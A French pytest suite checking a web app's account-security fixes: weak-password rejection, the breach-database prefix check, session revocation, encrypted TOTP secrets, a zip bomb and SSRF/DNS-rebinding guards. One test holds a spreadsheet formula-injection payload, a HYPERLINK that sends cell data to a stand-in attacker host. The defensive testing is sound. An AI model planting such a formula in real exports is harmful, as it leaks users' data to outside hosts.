"""Sécurité des comptes (audit de sécurité de décembre 2026) : mots de passe connus, politique des comptes,
alerte de nouvelle adresse, mes sessions, secrets TOTP chiffrés, injection de formule, SSRF."""

import io
import zipfile

import pyotp
import pytest
from httpx import ASGITransport, AsyncClient
from openpyxl import load_workbook
from sqlalchemy import select

from app import checks, notify, passwords
from app.db import get_db
from app.documents import readers
from app.main import app
from app.models import AuditLog, Notification, User, UserSession
from app.security import open_totp, password_problems, seal_totp, totp_is_sealed, totp_step

from .conftest import PASSWORD, login


def client(ip: str) -> AsyncClient:
    return AsyncClient(
        transport=ASGITransport(app=app, client=(ip, 4000)),
        base_url="http://test",
        headers={"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0"},
    )


async def db_session():
    gen = app.dependency_overrides[get_db]()
    return gen, await gen.__anext__()


async def sign_in(ip: str, who: str = "tech", **extra) -> tuple[AsyncClient, str]:
    c = client(ip)
    r = await c.post("/api/auth/login", json={"email": f"{who}@exemple.fr", "password": PASSWORD, **extra})
    assert r.status_code == 200, r.text
    return c, r.json()["csrf_token"]


# --- Mots de passe ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "pw",
    ["Soleil2025!!", "P@ssw0rd-1234", "Marseille13!!", "Azerty123456!", "Mindmapper2026!", "4zerty-2024!!"],
)
def test_mots_de_passe_courants_refuses(pw):
    assert passwords.common_problem(pw), pw
    assert password_problems(pw, "a@b.fr")


@pytest.mark.parametrize("pw", ["Correct-horse-battery-7", "Ma-Chèvre-Grimpe-Au-Toit-7", "Vu7#kLp9!qRz2"])
def test_phrases_de_passe_acceptees(pw):
    assert passwords.common_problem(pw) is None
    assert password_problems(pw, "a@b.fr") == []


def test_mots_interdits_et_longueur():
    assert password_problems("Acme-Industrie-2026", "a@b.fr", banned_words=("acme",))
    assert "au moins 16 caractères" in password_problems("Vu7#kLp9!qRz2", "a@b.fr", min_length=16)


def test_hibp_ne_transmet_que_le_prefixe(monkeypatch):
    sent = []

    def fake(prefix):
        sent.append(prefix)
        # SHA-1 de « Correct-horse-battery-7 » : on renvoie son suffixe pour simuler une fuite
        import hashlib

        full = hashlib.sha1(b"Correct-horse-battery-7").hexdigest().upper()  # noqa: S324
        return f"0000000000000000000000000000000000A:3\r\n{full[5:]}:42\r\n"

    monkeypatch.setattr(passwords, "_hibp_suffixes", fake)
    assert passwords.pwned_count("Correct-horse-battery-7") == 42
    assert len(sent) == 1 and len(sent[0]) == 5

    def down(prefix):
        raise OSError("hors ligne")

    monkeypatch.setattr(passwords, "_hibp_suffixes", down)
    assert passwords.pwned_count("Correct-horse-battery-7") is None


async def test_changement_refuse_un_mot_de_passe_courant(ctx):
    c, csrf = await login("tech")
    r = await c.post(
        "/api/auth/password",
        json={"current_password": PASSWORD, "new_password": "Soleil2025!!"},
        headers={"X-CSRF-Token": csrf},
    )
    assert r.status_code == 422
    assert any("trop courant" in p for p in r.json()["detail"]["problems"])


# --- Politique des comptes -------------------------------------------------------------------


async def test_politique_des_comptes(ctx):
    c, csrf = await login("admin")
    h = {"X-CSRF-Token": csrf}
    r = await c.get("/api/admin/security", headers=h)
    assert r.status_code == 200 and r.json()["accounts"]["min_length"] == 12

    policy = {"min_length": 14, "hibp_online": False, "banned_words": ["Exemple"], "mfa_admins": True}
    # Sans le bon mot de passe : refusé
    r = await c.put("/api/admin/security/accounts", json={"accounts": policy, "password": "faux"}, headers=h)
    assert r.status_code == 400
    r = await c.put("/api/admin/security/accounts", json={"accounts": policy, "password": PASSWORD}, headers=h)
    assert r.status_code == 200, r.text
    assert r.json()["banned_words"] == ["exemple"]

    # L'administrateur sans TOTP doit maintenant la configurer avant tout le reste
    r = await c.get("/api/projects", headers=h)
    assert r.status_code == 403 and r.json()["detail"] == "mfa_enrollment_required"
    # Les autres comptes ne sont pas concernés
    t, _ = await login("tech")
    assert (await t.get("/api/projects")).status_code == 200

    # Longueur et mots interdits appliqués au changement de mot de passe
    t, csrf_t = await login("tech")
    r = await t.post(
        "/api/auth/password",
        json={"current_password": PASSWORD, "new_password": "Vu7#kLp9!qRz2"},
        headers={"X-CSRF-Token": csrf_t},
    )
    assert r.status_code == 422 and "au moins 14 caractères" in r.json()["detail"]["problems"]

    # La politique ne passe pas par la route générale de personnalisation
    gen, db = await db_session()
    actions = (await db.execute(select(AuditLog.action))).scalars().all()
    assert "security_policy" in actions


# --- Alerte de nouvelle adresse ----------------------------------------------------------------


async def test_alerte_connexion_depuis_une_nouvelle_adresse(ctx):
    await sign_in("198.51.100.7")
    await sign_in("198.51.100.7")
    gen, db = await db_session()
    assert (await db.execute(select(Notification))).first() is None  # adresse habituelle : rien
    await sign_in("203.0.113.99")
    notes = (await db.execute(select(Notification))).scalars().all()
    assert len(notes) == 1 and notes[0].event == "security"
    assert "203.0.113.99" in notes[0].body
    events = (await db.execute(select(AuditLog).where(AuditLog.action == "login_new_ip"))).scalars().all()
    assert len(events) == 1 and events[0].after["ip"] == "203.0.113.99"


# --- Mes sessions ------------------------------------------------------------------------------


async def test_mes_sessions(ctx):
    a, csrf_a = await sign_in("198.51.100.1")
    b, _ = await sign_in("198.51.100.2")
    c, _ = await sign_in("198.51.100.3")
    r = await a.get("/api/auth/sessions")
    rows = r.json()
    assert len(rows) == 3 and sum(s["current"] for s in rows) == 1
    assert all("Firefox" in s["user_agent"] for s in rows)
    assert all(len(s["id"]) == 16 for s in rows)
    other = next(s for s in rows if s["ip"] == "198.51.100.2")
    assert (await a.delete(f"/api/auth/sessions/{other['id']}", headers={"X-CSRF-Token": csrf_a})).status_code == 204
    assert (await b.get("/api/auth/me")).status_code == 401
    assert (await c.get("/api/auth/me")).status_code == 200
    # Toutes les autres : la session courante reste ouverte
    assert (await a.delete("/api/auth/sessions/others", headers={"X-CSRF-Token": csrf_a})).status_code == 204
    assert (await c.get("/api/auth/me")).status_code == 401
    assert (await a.get("/api/auth/me")).status_code == 200
    # Pas de suppression sans jeton CSRF, ni d'identifiant fantaisiste
    assert (await a.delete("/api/auth/sessions/others")).status_code == 403
    r = await a.delete("/api/auth/sessions/zz%25", headers={"X-CSRF-Token": csrf_a})
    assert r.status_code == 404


async def test_sessions_d_un_autre_compte_intouchables(ctx):
    a, csrf_a = await sign_in("198.51.100.1", "tech")
    b, _ = await sign_in("198.51.100.2", "chef")
    gen, db = await db_session()
    chef = (await db.execute(select(User).where(User.email == "chef@exemple.fr"))).scalar_one()
    theirs = (await db.execute(select(UserSession).where(UserSession.user_id == chef.id))).scalar_one()
    r = await a.delete(f"/api/auth/sessions/{theirs.token_hash[:16]}", headers={"X-CSRF-Token": csrf_a})
    assert r.status_code == 404
    assert (await b.get("/api/auth/me")).status_code == 200


# --- TOTP chiffré ------------------------------------------------------------------------------


def test_secret_totp_chiffre():
    sealed = seal_totp("JBSWY3DPEHPK3PXP")
    assert totp_is_sealed(sealed) and "JBSWY3DPEHPK3PXP" not in sealed
    assert open_totp(sealed) == "JBSWY3DPEHPK3PXP"
    assert open_totp("JBSWY3DPEHPK3PXP") == "JBSWY3DPEHPK3PXP"  # valeur d'avant le chiffrement
    code = pyotp.TOTP("JBSWY3DPEHPK3PXP").now()
    assert totp_step(sealed, code, None) is not None


async def test_totp_active_puis_chiffre_en_base(ctx):
    c, csrf = await login("tech")
    h = {"X-CSRF-Token": csrf}
    setup = (await c.post("/api/auth/mfa/setup", json={"password": PASSWORD}, headers=h)).json()
    r = await c.post("/api/auth/mfa/enable", json={"otp": pyotp.TOTP(setup["secret"]).now()}, headers=h)
    assert r.status_code == 200
    gen, db = await db_session()
    user = (await db.execute(select(User).where(User.email == "tech@exemple.fr"))).scalar_one()
    assert totp_is_sealed(user.mfa_secret) and setup["secret"] not in user.mfa_secret


async def test_ancien_secret_en_clair_chiffre_a_la_connexion(ctx):
    gen, db = await db_session()
    user = (await db.execute(select(User).where(User.email == "tech@exemple.fr"))).scalar_one()
    user.mfa_secret = "JBSWY3DPEHPK3PXP"  # noqa: S105 - secret de test
    await db.commit()
    await sign_in("198.51.100.4", otp=pyotp.TOTP("JBSWY3DPEHPK3PXP").now())
    await db.refresh(user)
    assert totp_is_sealed(user.mfa_secret)


# --- Exports et fichiers -----------------------------------------------------------------------


async def test_pas_de_formule_injectee_dans_le_classeur(ctx):
    c, csrf = await login("chef")
    h = {"X-CSRF-Token": csrf}
    pid = ctx["project"]
    evil = '=HYPERLINK("http://attaquant.example/"&A1,"clic")'
    r = await c.post(f"/api/projects/{pid}/nodes", json={"title": evil, "kind": "tache"}, headers=h)
    assert r.status_code == 201, r.text
    r = await c.post(f"/api/projects/{pid}/exports/xlsx", json={}, headers=h)
    assert r.status_code == 200, r.text
    wb = load_workbook(io.BytesIO(r.content))
    found = [cell for ws in wb.worksheets for row in ws.iter_rows() for cell in row if cell.value == evil]
    assert found, "le titre doit apparaître tel quel"
    assert all(cell.data_type == "s" for cell in found)


def test_bombe_de_decompression_refusee():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("word/document.xml", b"<a>" + b"0" * 30_000_000 + b"</a>")
    with pytest.raises(readers.ReadError):
        readers._zip(buf.getvalue())


# --- SSRF --------------------------------------------------------------------------------------


def test_reseau_trop_large_du_plan_ignore():
    import ipaddress

    assert not checks.narrow_enough(ipaddress.ip_network("0.0.0.0/1"))
    assert not checks.narrow_enough(ipaddress.ip_network("0.0.0.0/4"))
    # Depuis l'audit du 10/12 : /16 au plus large par défaut (un /8 servait à sonder tout le réseau)
    assert not checks.narrow_enough(ipaddress.ip_network("10.0.0.0/8"))
    assert checks.narrow_enough(ipaddress.ip_network("10.20.0.0/16"))
    assert checks.narrow_enough(ipaddress.ip_network("10.0.0.0/8"), {4: 8, 6: 32})
    assert not checks.narrow_enough(ipaddress.ip_network("2001::/16"))
    assert not checks.narrow_enough(ipaddress.ip_network("2001:db8::/32"))
    assert checks.narrow_enough(ipaddress.ip_network("2001:db8:10::/48"))


def test_webhook_cgnat_et_reserves_refuses():
    for url in ("https://100.64.1.1/h", "https://198.18.0.5/h", "https://192.0.0.8/h"):
        with pytest.raises(notify.UnsafeTarget):
            notify.check_url(url, allow_private=False, https_only=True)


def test_webhook_connexion_a_l_adresse_verifiee(monkeypatch):
    """L'envoi se connecte à l'adresse vérifiée, sans nouvelle résolution du nom (DNS rebinding)."""
    answers = iter(["93.184.215.14", "127.0.0.1"])
    monkeypatch.setattr(
        notify.socket,
        "getaddrinfo",
        lambda *a, **k: [(2, 1, 6, "", (next(answers), 443))],
    )
    address = notify.check_url("https://hook.example/x", allow_private=False, https_only=True)
    assert address == "93.184.215.14"
    seen = []

    def fake_connect(addr, timeout=None, *a, **k):
        seen.append(addr)
        raise OSError("arrêt du test")

    monkeypatch.setattr(notify.socket, "create_connection", fake_connect)
    with pytest.raises(OSError):
        notify._post_json("https://hook.example/x", {"a": 1}, address)
    assert seen == [("93.184.215.14", None)] or seen[0][0] == "93.184.215.14"
